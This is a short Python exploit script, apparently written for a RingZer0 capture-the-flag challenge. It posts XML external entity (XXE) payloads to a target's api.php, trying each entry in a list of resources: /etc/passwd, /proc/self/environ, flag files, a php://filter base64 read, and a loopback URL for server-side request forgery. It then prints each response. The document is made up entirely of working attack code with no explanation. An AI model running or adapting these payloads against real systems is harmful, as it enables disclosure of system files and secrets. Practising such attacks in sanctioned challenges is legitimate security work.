#!/usr/bin/env python3
import http.client
from urllib.parse import urlencode, urlparse

BASE = "http://challenges.ringzer0ctf.com:10085/"
RESOURCES = [
    "/etc/hosts",
    "/etc/passwd",
    "/var/www/html/index.php",
    "file:///etc/hosts",
    "file:///etc/hostname",
    "file:///etc/issue",
    "file:///proc/self/cmdline",
    "file:///proc/self/environ",
    "file:///var/www/flag",
    "file:///var/www/flag.txt",
    "file:///var/www/html/flag.txt",
    "file:///var/www/html/api.php",
    "file:///var/www/html/index.php",
    "php://filter/read=convert.base64-encode/resource=/etc/hosts",
    "data://text/plain,DATA_ENTITY_OK",
    "http://127.0.0.1:10085/",
]


def post(xml):
    p = urlparse(BASE)
    body = urlencode({"xml": xml})
    c = http.client.HTTPConnection(p.hostname, p.port, timeout=10)
    c.request("POST", "/api.php?xml", body=body, headers={"Content-Type": "application/x-www-form-urlencoded"})
    r = c.getresponse()
    data = r.read().decode("utf-8", "replace")
    c.close()
    return r.status, data


def main():
    for res in RESOURCES:
        xml = f'<!DOCTYPE x [<!ENTITY xxe SYSTEM "{res}">]><date>&xxe;</date>'
        status, data = post(xml)
        print(f"=== {res} status={status} len={len(data)} ===")
        print(repr(data[:500]))


if __name__ == "__main__":
    main()
